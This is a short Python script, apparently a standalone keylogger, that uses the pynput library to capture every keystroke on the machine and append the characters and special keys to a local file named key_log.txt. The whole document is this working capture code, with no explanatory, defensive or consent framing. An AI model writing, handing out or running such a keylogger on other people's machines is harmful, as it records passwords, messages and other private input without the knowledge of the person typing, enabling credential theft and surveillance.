from pynput import keyboard

def on_press(key):
    with open("key_log.txt", "a") as log:
        try:
            log.write(key.char)
        except:
            log.write(f"[{key}]")

with keyboard.Listener(on_press=on_press) as listener:
    listener.join()
